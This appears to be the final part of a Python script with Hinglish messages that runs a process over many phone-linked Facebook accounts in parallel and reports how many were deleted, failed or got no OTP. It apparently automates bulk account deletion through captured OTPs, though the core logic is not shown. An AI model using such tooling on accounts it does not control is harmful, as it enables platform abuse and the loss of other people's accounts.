            print(Fore.RED + "\n[INFO] Koi online device nahi mila.")
            continue

        print(Fore.CYAN + f"\n{'─'*54}")
        print(Fore.CYAN + f"  {len(all_devices)} numbers process honge:")
        for d in all_devices:
            print(Fore.WHITE + f"    📱 {d['phone']} — {d['fb_url'][:45]}")
        print(Fore.CYAN + f"{'─'*54}\n")

        inc("total", len(all_devices))

        # ── Process parallel ──────────────────────
        with ThreadPoolExecutor(max_workers=WORKERS) as pool:
            futs = {pool.submit(process_device, dev): dev["phone"] for dev in all_devices}
            for fut in as_completed(futs):
                phone = futs[fut]
                try:
                    fut.result()
                except Exception as e:
                    p(Fore.RED, f"[CRASH] {phone}: {e}")
                    inc("fail")

        # ── Summary ───────────────────────────────
        print(Fore.CYAN + f"\n{'='*54}")
        print(Fore.GREEN  + f"  ✅ Deleted  : {stats['success']}")
        print(Fore.RED    + f"  ❌ Failed   : {stats['fail']}")
        print(Fore.YELLOW + f"  ⏳ No OTP   : {stats['no_otp']}")
        print(Fore.WHITE  + f"  📱 Total    : {stats['total']}")
        print(Fore.CYAN   + f"  📁 Log      : {OUTPUT_FILE}")
        print(Fore.CYAN   + f"{'='*54}")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(Fore.YELLOW + f"\n[STOP] User ne band kiya.")
        print(Fore.GREEN  + f"  ✅ {stats['success']} accounts deleted.")
        print(Fore.RED    + f"  ❌ {stats['fail']} failed.")
